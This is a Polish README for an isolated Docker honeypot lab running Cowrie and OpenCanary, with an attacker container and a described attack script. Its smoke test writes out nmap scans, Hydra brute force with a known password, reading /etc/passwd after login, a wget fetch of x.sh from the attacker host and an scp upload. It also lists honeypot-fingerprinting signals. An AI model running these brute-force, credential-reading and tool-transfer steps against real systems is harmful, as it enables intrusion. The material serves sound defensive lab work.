# Honeypot w odizolowanym laboratorium (Docker)

## Wymagania
- Docker Engine z pluginem Compose (`docker compose`); testowane na Docker 29.10.2 + Compose v5.8.1 (Debian 13)
- Sieć `labnet` używa trybu `gateway_mode_ipv4: isolated` (most bez adresu na hoście)

## Start
```bash
docker compose up -d --build
docker compose ps
```

Cowrie działa jako użytkownik `1000:1000`, żeby pliki w `logs/` należały do użytkownika hosta.
Jeśli masz inny UID/GID:
```bash
LAB_UID=$(id -u) LAB_GID=$(id -g) docker compose up -d --build
```

## Adresy w sieci labnet (10.66.0.0/24, internal)
| Host | IP | Udaje |
|---|---|---|
| hp-cowrie (srv-backup01) | 10.66.0.10 | Linux: SSH 22, Telnet 23 |
| hp-opencanary (WS-KSIEG-01) | 10.66.0.20 | Windows: FTP 21, HTTP 80 (IIS), MSSQL 1433, RDP 3389 |
| hp-attacker | 10.66.0.100 | kontrolowane zrodlo ruchu |

Sieć nie ma wyjścia do internetu, a host nie ma w niej adresu: kontenery nie dosięgną usług hosta,
a host nie dosięgnie honeypotów (logi czyta się z plików w `logs/`).

## Test dymny
```bash
docker compose exec attacker bash

# izolacja - ma NIE dzialac
curl -m 5 https://example.com || echo "OK: brak internetu"

# skan
nmap -sV 10.66.0.10 10.66.0.20

# brute force SSH (jedno poprawne konto: admin / Backup2024!)
hydra -L /wordlists/users.txt -P /wordlists/passwords.txt -t 4 ssh://10.66.0.10

# sesja "po wlamaniu"
sshpass -p 'Backup2024!' ssh -o StrictHostKeyChecking=no admin@10.66.0.10 \
  'uname -a; id; cat /etc/passwd; wget http://10.66.0.100/x.sh'

# upload pliku (Cowrie zapisze go w logs/cowrie/lib/downloads/<sha256>)
echo 'echo pwned' > /tmp/x.sh
sshpass -p 'Backup2024!' scp -o StrictHostKeyChecking=no /tmp/x.sh admin@10.66.0.10:/tmp/

# uslugi "Windows"
curl -s -d 'username=admin&password=admin' http://10.66.0.20/index.html -o /dev/null -w '%{http_code}\n'
lftp -u admin,admin -e 'ls; bye' 10.66.0.20
tsql -H 10.66.0.20 -p 1433 -U sa -P sa
nmap -p 3389 --script rdp-ntlm-info 10.66.0.20
```

## Logi (na hoscie)
- Cowrie: `logs/cowrie/log/cowrie.json` (JSON lines; zdarzenia `cowrie.login.failed`, `cowrie.login.success`, `cowrie.command.input`, ...)
- Cowrie, nagrania sesji: `logs/cowrie/lib/tty/`, odtwarzanie:
  `docker exec -w /cowrie/cowrie-git hp-cowrie /cowrie/cowrie-env/bin/python3 -m cowrie.scripts.playlog -m 0 var/lib/cowrie/tty/<plik>`
- Cowrie, przeslane pliki: `logs/cowrie/lib/downloads/` (nazwa = SHA-256)
- OpenCanary: `logs/opencanary/opencanary.log` (JSON lines; pole `logtype` = typ zdarzenia)

Na zywo: `tail -f logs/cowrie/log/cowrie.json | jq -c '{t:.timestamp,e:.eventid,src:.src_ip,u:.username,p:.password,cmd:.input}'`

## Reset danych
```bash
docker compose down
./clear-logs.sh
```

## Działanie skryptu z atakami

### Funkcje

### recon()
Skanuje oba cele nmapem na dwa sposoby:
- TCP connect scan (`-sT`) – pełny handshake, nie wymaga roota, łatwiejszy do wykrycia.
- SYN scan (`-sS`) – half-open scan, wymaga roota, cichszy; z `-sV` (wersje usług) i `-O` (wykrywanie OS).

### bruteforce_ssh()
Atak słownikowy Hydrą na SSH:
- `-L` / `-P` – listy loginów i haseł,
- `-t 4` – 4 wątki równolegle,
- `-f` – zatrzymaj się po pierwszym trafieniu,
- `-o` – zapis wyniku do pliku.

### post_exploitation_session(user, pass)
Symuluje działania po włamaniu:
1. Przez SSH (heredoc) wykonuje komendy rozpoznawcze: whoami, id, uname -a, hostname,
   ip a / ifconfig, ps aux, netstat/ss, cat /etc/passwd, sudo -l.
2. Próbuje pobrać nc.exe z hosta Windows (wget) – symulacja ingress tool transfer,
   w honeypocie zwykle nieudana (oczekiwane).
3. Wysyła plik testowy przez SCP na zaatakowaną maszynę – symulacja uploadu narzędzia.

### bruteforce_ftp()
- Próba logowania anonimowego (user anonymous / guest) – sprawdza częsty błąd konfiguracyjny.
- Właściwy brute force Hydrą na koncie admin.

### bruteforce_http()
Atak na formularz logowania (/login.aspx) metodą http-post-form; Hydra rozpoznaje
nieudane próby po tekście "incorrect" w odpowiedzi serwera.

### bruteforce_mssql()
Brute force na koncie sa (domyślne konto administracyjne MSSQL).

### bruteforce_rdp()
Brute force na koncie administrator przez RDP; `-t 1` (jedno połączenie naraz),
bo RDP łatwo się blokuje przy wielu równoczesnych próbach.

### fingerprint_honeypot()
- Banner grabbing – sprawdza odpowiedzi powitalne usług na każdym porcie (nc).
- Szczegółowy skan nmapem (-sV -sC -O --version-intensity 9).
- Lista 10 typowych sygnałów wskazujących na honeypot (materiał informacyjny,
  nie wykonuje żadnych komend): niespójne bannery, zbyt regularne czasy odpowiedzi,
  brak naturalnego ruchu wychodzącego, znane stringi silników honeypot
  (Cowrie, Dionaea, Conpot) itd.

## Kolejność wykonania (main())

1. recon
2. bruteforce_ssh
3. post_exploitation_session (dane logowania – docelowo z wyniku Hydry)
4. bruteforce_ftp
5. bruteforce_http
6. bruteforce_mssql
7. bruteforce_rdp
8. fingerprint_honeypot

Symuluje pełny łańcuch działań atakującego: rekonesans → brute force →
działania po włamaniu → atak na pozostałe usługi → próba identyfikacji honeypota.

## Uruchomienie skryptu
```bash
docker compose exec attacker /scripts/attacks.sh
```
